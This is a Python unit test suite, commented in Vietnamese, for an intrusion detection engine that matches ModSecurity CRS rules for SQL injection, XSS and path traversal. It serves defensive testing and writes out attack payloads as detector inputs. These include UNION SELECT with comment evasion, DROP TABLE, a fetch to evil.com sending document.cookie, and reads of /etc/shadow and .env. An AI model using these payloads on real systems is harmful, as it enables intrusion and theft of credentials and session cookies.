"""
Comprehensive Unit & Security Test Suite for Tran Tam - Detection Engine (SQLi, XSS, Path Traversal).
Kiểm thử toàn diện:
1. Độ phủ 100% ModSecurity CRS Rule IDs (942100-942150, 941100-941140, 930100-930140)
2. Quét đa trường (target_field reporting chính xác ở tất cả các vị trí)
3. Chữ hoa thường lẫn lộn (UnIoN SeLeCt, sCrIpT)
4. Double URL encode (%252e%252e%252f)
5. Payload né luật qua inline comments (UNION/**/SELECT)
6. Chống báo động giả (Zero False Positives: app.environment.js, sleep (5 minutes))
7. Phân giải thứ tự ưu tiên khi xung đột payload (SQLi > XSS > Path Traversal)
8. Khả năng chống chịu lỗi (Null-safety & Empty events)
9. Hiệu năng & Chống tấn công từ chối dịch vụ ReDoS (100KB < 0.5s)
"""

import sys
import os
import time
import unittest

# Đưa đường dẫn gốc vào sys.path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..")))

from m4_ids.m4_ids_engine.detection_engine.rules.regex_engine import PatternMatcher


class TestDetectionEngine(unittest.TestCase):
    def setUp(self):
        self.matcher = PatternMatcher()

    # ==========================================================================
    # 1. KIỂM THỬ TỪNG RULE ID ĐỘC LẬP (MỖI RULE ÍT NHẤT 1 PAYLOAD DƯƠNG TÍNH)
    # ==========================================================================

    # --- A. SQL Injection (CRS 942100 - 942150) ---
    def test_sqli_rule_942100_tautology(self):
        event = {"decoded_request_path": "/login?id=admin' OR '1'='1"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "SQL_INJECTION")
        self.assertEqual(res.rule_id, "CRS-942100")

    def test_sqli_rule_942110_union_select(self):
        event = {"query_string": "q=1 UNION SELECT null, username, password FROM users"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "SQL_INJECTION")
        self.assertEqual(res.rule_id, "CRS-942110")

    def test_sqli_rule_942120_schema_probe(self):
        event = {"query_params": {"tbl": "1 FROM information_schema.tables"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "SQL_INJECTION")
        self.assertEqual(res.rule_id, "CRS-942120")

    def test_sqli_rule_942130_time_blind(self):
        event = {"query_params": {"id": "1 AND sleep(5)"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "SQL_INJECTION")
        self.assertEqual(res.rule_id, "CRS-942130")

    def test_sqli_rule_942140_stacked_exec(self):
        event = {"body": "id=10; DROP TABLE customers"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "SQL_INJECTION")
        self.assertEqual(res.rule_id, "CRS-942140")

    def test_sqli_rule_942150_comment_truncation(self):
        event = {"query_params": {"user": "admin'--"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "SQL_INJECTION")
        self.assertEqual(res.rule_id, "CRS-942150")

    # --- B. Cross-Site Scripting (CRS 941100 - 941140) ---
    def test_xss_rule_941100_script_tag(self):
        event = {"body": "<script>alert('XSS')</script>"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "XSS")
        self.assertEqual(res.rule_id, "CRS-941100")

    def test_xss_rule_941110_event_handler(self):
        event = {"query_params": {"img": "<img src=x onerror=alert(1)>"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "XSS")
        self.assertEqual(res.rule_id, "CRS-941110")

    def test_xss_rule_941120_pseudo_protocol(self):
        event = {"query_params": {"redirect": "javascript:alert(1)"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "XSS")
        self.assertEqual(res.rule_id, "CRS-941120")

    def test_xss_rule_941130_dom_sink(self):
        event = {"body": "fetch('http://evil.com?c=' + document.cookie)"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "XSS")
        self.assertEqual(res.rule_id, "CRS-941130")

    def test_xss_rule_941140_vector_tags(self):
        event = {"body": "<iframe src='http://attacker.com/malicious.html'></iframe>"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "XSS")
        self.assertEqual(res.rule_id, "CRS-941140")

    # --- C. Path Traversal & LFI (CRS 930100 - 930140) ---
    def test_traversal_rule_930100_dot_dot_slash(self):
        event = {"decoded_request_path": "/download?file=../../../../var/log"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "PATH_TRAVERSAL")
        self.assertEqual(res.rule_id, "CRS-930100")

    def test_traversal_rule_930110_sensitive_linux(self):
        event = {"query_params": {"f": "/etc/shadow"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "PATH_TRAVERSAL")
        self.assertEqual(res.rule_id, "CRS-930110")

    def test_traversal_rule_930120_sensitive_windows(self):
        event = {"query_params": {"path": "windows/win.ini"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "PATH_TRAVERSAL")
        self.assertEqual(res.rule_id, "CRS-930120")

    def test_traversal_rule_930130_config_leak(self):
        event = {"decoded_request_path": "/.env"}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "PATH_TRAVERSAL")
        self.assertEqual(res.rule_id, "CRS-930130")

    def test_traversal_rule_930140_null_byte(self):
        event = {"query_params": {"file": "avatar.jpg%00.php"}}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "PATH_TRAVERSAL")
        self.assertEqual(res.rule_id, "CRS-930140")

    # ==========================================================================
    # 2. KIỂM THỬ TARGET_FIELD BÁO ĐÚNG VỊ TRÍ CHO CÙNG MỘT PAYLOAD
    # ==========================================================================
    def test_target_field_locations(self):
        payload = "' OR '1'='1"

        # 1. raw_request_path
        ev1 = {"raw_request_path": f"/search?q={payload}"}
        res1 = self.matcher.scan_request(ev1)
        self.assertEqual(res1.target_field, "raw_request_path")

        # 2. decoded_request_path (khác raw_request_path)
        ev2 = {"raw_request_path": "/search", "decoded_request_path": f"/search?q={payload}"}
        res2 = self.matcher.scan_request(ev2)
        self.assertEqual(res2.target_field, "decoded_request_path")

        # 3. query_string
        ev3 = {"query_string": f"name=user&token={payload}"}
        res3 = self.matcher.scan_request(ev3)
        self.assertEqual(res3.target_field, "query_string")

        # 4. query_param_key
        ev4 = {"query_params": {f"{payload}": "normal_val"}}
        res4 = self.matcher.scan_request(ev4)
        self.assertEqual(res4.target_field, f"query_param_key[{payload}]")

        # 5. query_param_val (single value)
        ev5 = {"query_params": {"username": payload}}
        res5 = self.matcher.scan_request(ev5)
        self.assertEqual(res5.target_field, "query_param_val[username]")

        # 6. query_param_val (list value)
        ev6 = {"query_params": {"filter": ["clean", payload]}}
        res6 = self.matcher.scan_request(ev6)
        self.assertEqual(res6.target_field, "query_param_val[filter]")

        # 7. user_agent
        ev7 = {"user_agent": f"Mozilla/5.0 ({payload})"}
        res7 = self.matcher.scan_request(ev7)
        self.assertEqual(res7.target_field, "user_agent")

        # 8. referer
        ev8 = {"referer": f"https://example.com/checkout?code={payload}"}
        res8 = self.matcher.scan_request(ev8)
        self.assertEqual(res8.target_field, "referer")

        # 9. body_payload
        ev9 = {"body": f'{{"auth": "{payload}"}}'}
        res9 = self.matcher.scan_request(ev9)
        self.assertEqual(res9.target_field, "body_payload")

    # ==========================================================================
    # 3. KIỂM THỬ CHỮ HOA THƯỜNG LẪN LỘN (CASE INSENSITIVITY)
    # ==========================================================================
    def test_case_insensitivity_mixed_payloads(self):
        # SQLi mixed case
        ev1 = {"query_params": {"q": "UnIoN SeLeCt 1,2,3"}}
        res1 = self.matcher.scan_request(ev1)
        self.assertIsNotNone(res1)
        self.assertEqual(res1.rule_id, "CRS-942110")

        # XSS mixed case
        ev2 = {"body": "<sCrIpT>alert(1)</ScRiPt>"}
        res2 = self.matcher.scan_request(ev2)
        self.assertIsNotNone(res2)
        self.assertEqual(res2.rule_id, "CRS-941100")

        # XSS Event handler mixed case
        ev3 = {"query_params": {"x": "<img src=x OnErRoR=alert(1)>"}}
        res3 = self.matcher.scan_request(ev3)
        self.assertIsNotNone(res3)
        self.assertEqual(res3.rule_id, "CRS-941110")

    # ==========================================================================
    # 4. KIỂM THỬ DOUBLE URL ENCODE
    # ==========================================================================
    def test_double_url_encoding_detection(self):
        # %252e%252e%252f là double URL encode của ../
        # %252e giải mã lần 1 ra %2e, giải mã lần 2 ra .
        ev = {"raw_request_path": "/images/%252e%252e%252f%252e%252e%252fetc/passwd"}
        res = self.matcher.scan_request(ev)
        self.assertIsNotNone(res)
        self.assertEqual(res.attack_type, "PATH_TRAVERSAL")
        # Phát hiện thành công thông qua multi-layer decode hoặc pattern double-encode
        self.assertIn(res.rule_id, ["CRS-930100", "CRS-930110"])

    # ==========================================================================
    # 5. KIỂM THỬ PAYLOAD NÉ LUẬT VỚI INLINE COMMENTS (UNION/**/SELECT)
    # ==========================================================================
    def test_evasion_union_inline_comments(self):
        ev1 = {"query_params": {"id": "1 UNION/**/SELECT 1, 2, 3"}}
        res1 = self.matcher.scan_request(ev1)
        self.assertIsNotNone(res1, "Phải phát hiện được UNION/**/SELECT qua inline comments")
        self.assertEqual(res1.rule_id, "CRS-942110")

        ev2 = {"query_params": {"id": "1 uNiOn/*bypass_filter*/ALL/*random*/sElEcT name, pass FROM users"}}
        res2 = self.matcher.scan_request(ev2)
        self.assertIsNotNone(res2)
        self.assertEqual(res2.rule_id, "CRS-942110")

    # ==========================================================================
    # 6. KIỂM THỬ KHÔNG BÁO ĐỘNG GIẢ (ZERO FALSE POSITIVES)
    # ==========================================================================
    def test_clean_requests_no_false_positive(self):
        # Ca 1: File JavaScript có chứa từ 'environment' không dính luật '.env'
        ev_env_js = {"decoded_request_path": "/static/js/app.environment.js"}
        res = self.matcher.scan_request(ev_env_js)
        self.assertIsNone(res, "app.environment.js không được coi là tấn công .env")

        # Ca 2: Tìm kiếm chữ 'sleep (5 minutes)' không dính hàm sleep(...) trong SQLi
        ev_sleep_text = {"query_params": {"q": "sleep (5 minutes)"}}
        res = self.matcher.scan_request(ev_sleep_text)
        self.assertIsNone(res, "'sleep (5 minutes)' không được coi là SQLi Time-blind")

        # Ca 3: Các request thương mại điện tử, tin tức hợp lệ
        clean_events = [
            {"decoded_request_path": "/home", "user_agent": "Mozilla/5.0 Chrome/120.0"},
            {"query_params": {"search": "laptops under $500", "sort": "asc"}},
            {"decoded_request_path": "/blog/how-to-sleep-(8-hours)-daily"},
            {"body": "{\"comment\": \"Great article about environment protection!\"}"},
            {"query_params": {"email": "john.doe@company.com", "phone": "+84901234567"}}
        ]
        for ev in clean_events:
            self.assertIsNone(self.matcher.scan_request(ev), f"Báo động giả trên request sạch: {ev}")

    # ==========================================================================
    # 7. KIỂM THỬ THỨ TỰ ƯU TIÊN KHI PAYLOAD CHỨA CẢ SQLI VÀ XSS
    # ==========================================================================
    def test_priority_sqli_over_xss(self):
        """
        Quy tắc thứ tự ưu tiên:
        1. SQL_INJECTION (CRITICAL)
        2. XSS (CRITICAL/HIGH)
        3. PATH_TRAVERSAL (CRITICAL/HIGH)
        Khi payload vừa chứa vector SQLi (' OR '1'='1) vừa chứa XSS (<script>alert(1)</script>),
        Detection Engine phải ưu tiên phân loại là SQL_INJECTION.
        """
        payload_combo = "<script>alert('XSS')</script>' OR '1'='1"
        event = {"body": payload_combo}
        res = self.matcher.scan_request(event)
        self.assertIsNotNone(res)
        self.assertEqual(
            res.attack_type,
            "SQL_INJECTION",
            "Khi request chứa đồng thời SQLi và XSS, SQL_INJECTION phải được ưu tiên phân loại trước."
        )

    # ==========================================================================
    # 8. KIỂM THỬ EVENT RỖNG / NULL-SAFETY
    # ==========================================================================
    def test_empty_and_null_safety(self):
        # Event None
        self.assertIsNone(self.matcher.scan_request(None))
        # Event rỗng {}
        self.assertIsNone(self.matcher.scan_request({}))
        # Event chứa các trường None hoặc rỗng
        malformed_event = {
            "raw_request_path": None,
            "query_params": None,
            "user_agent": None,
            "referer": None,
            "body": None,
            "extra_field": 12345
        }
        self.assertIsNone(self.matcher.scan_request(malformed_event))

        # Query params chứa key/value rỗng hoặc None
        query_none_event = {
            "query_params": {
                "clean_key": None,
                None: "clean_val",
                "list_with_none": [None, "valid_value"]
            }
        }
        self.assertIsNone(self.matcher.scan_request(query_none_event))

    # ==========================================================================
    # 9. KIỂM THỬ HIỆU NĂNG & CHỐNG REDOS VỚI PAYLOAD 100KB
    # ==========================================================================
    def test_redos_and_performance_large_payload(self):
        """
        Đảm bảo chuỗi payload lớn 100KB (100,000 ký tự) phải được quét xong dưới 0.5 giây
        nhằm ngăn chặn tấn công từ chối dịch vụ Regex (ReDoS).
        """
        # Tạo chuỗi 100,000 ký tự gồm text ngẫu nhiên có dấu cách và từ khóa gần khớp
        large_payload = ("The quick brown fox jumps over the lazy dog. " * 2200)[:100000]
        event = {
            "raw_request_path": "/api/v1/data_upload",
            "query_params": {"description": "Normal batch process"},
            "body": large_payload
        }

        t_start = time.perf_counter()
        res = self.matcher.scan_request(event)
        elapsed_time = time.perf_counter() - t_start

        self.assertIsNone(res, "Chuỗi 100KB không chứa payload độc hại không được báo động.")
        self.assertLess(
            elapsed_time,
            0.5,
            f"Thời gian quét payload 100KB là {elapsed_time:.4f}s, vượt ngưỡng tối đa 0.5s cho phép!"
        )
        print(f"\n [PERF] 100KB Payload scanned in: {elapsed_time:.4f} seconds (Threshold: < 0.5000s)")


if __name__ == "__main__":
    unittest.main()

